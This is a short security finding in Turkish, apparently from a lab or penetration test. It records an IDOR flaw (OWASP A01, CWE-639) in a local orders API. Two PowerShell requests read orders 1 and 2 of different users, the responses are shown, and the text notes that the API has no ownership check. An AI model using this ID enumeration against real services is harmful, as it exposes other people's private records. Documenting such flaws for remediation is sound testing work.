# Saldiri: IDOR (sahiplik kontrolu eksik)
Zafiyet: V4 | OWASP: A01 | CWE: CWE-639

Komut:
Invoke-RestMethod -Uri "http://127.0.0.1:8000/orders/1"
Invoke-RestMethod -Uri "http://127.0.0.1:8000/orders/2"

Sonuc:
orders/1 -> id=1, user_id=555, product_id=14, quantity=4
orders/2 -> id=2, user_id=285, product_id=7, quantity=2

Etki: Herhangi bir kullanici, kimlik dogrulamasi olmadan ID degistirerek
baska kullanicilara ait siparisleri (user_id, urun, adet) gorebiliyor.
Sahiplik kontrolu (orders.user_id ile istek yapan kullanicinin eslesmesi) yok.
